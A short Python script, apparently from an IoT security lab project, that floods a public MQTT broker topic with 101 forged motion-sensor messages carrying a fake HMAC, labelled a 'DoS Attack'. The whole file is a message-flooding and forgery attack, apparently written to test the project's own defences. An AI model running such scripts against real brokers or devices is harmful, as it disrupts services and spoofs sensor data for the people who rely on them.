import paho.mqtt.client as mqtt                      # Import MQTT library for communication between IoT devices and the broker
import json                                         # Import JSON library to parse messages received from the broker  
import time                                        # Import time library to generate timestamps and nonce values

BROKER = "broker.hivemq.com"                                    # Define the MQTT broker address
TOPIC = "ehab/security/system"                                  # Define the MQTT topic used for communication

client = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2)                  # Create MQTT client instance using Callback API version 2
client.connect(BROKER,1883,60)                            # Connect to the MQTT broker at the specified address and port

print("Starting DoS Attack...")

# Send a large number of MQTT messages rapidly to simulate flooding attack
for i in range(101):

    message = {
        "data":{
            "device":"ESP32_01",
            "event":"motion",
            "temp":30,
            "hum":50,
            "time":int(time.time()),
            "nonce":int(time.time() * 1000) % 1000000 + i
        },
        "hmac":"fakehmacattack"
    }

    payload = json.dumps(message,separators=(',',':'))                  # Convert Python dictionary into JSON payload format

    client.publish(TOPIC,payload)                                   # Publish the message to the MQTT topic
    time.sleep(0.007)  # Add a small delay between messages

    print("Message sent:",i)                 

print("DoS Attack Finished")                               

client.disconnect()                                      # Disconnect from the MQTT broker


